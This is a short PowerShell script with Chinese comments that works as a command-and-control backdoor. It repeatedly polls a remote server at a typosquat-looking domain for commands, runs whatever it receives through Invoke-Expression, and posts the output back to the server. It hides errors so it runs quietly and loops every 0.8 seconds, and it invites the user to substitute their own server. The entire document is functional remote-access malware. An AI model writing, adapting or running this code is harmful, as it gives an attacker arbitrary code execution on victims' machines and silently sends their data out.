$s = 'cdn.bpakcaging.xyz:8080'  #(更改自己的路徑)
$p = 'http://'
$id = '8cce49b0' # 假設這是設備 ID

while ($true) {
    try {
        # 1. 向遠端請求指令 (GET)
        $url_get = "${p}${s}/b86459bb?id=$id"
        $resp = Invoke-WebRequest -Uri $url_get -UseBasicParsing -ErrorAction Stop
        $c = $resp.Content

        # 2. 判斷是否要執行 (排除 None 或空值)
        if ($c -and $c -ne 'None') {
            # 執行指令並將結果轉為字串
            # Out-String 能確保執行結果（如表格）被完整轉成文字
            $r = iex $c | Out-String 

            # 3. 將結果 POST 回報 (POST)
            $url_post = "${p}${s}/27fe2489?id=$id"
            Invoke-WebRequest -Uri $url_post -Method POST -Body $r -UseBasicParsing -ErrorAction SilentlyContinue
        }
    }
    catch {
        # 如果連不上伺服器，安靜地等待下次循環，不要噴紅字
    }

    Start-Sleep -Seconds 0.8
}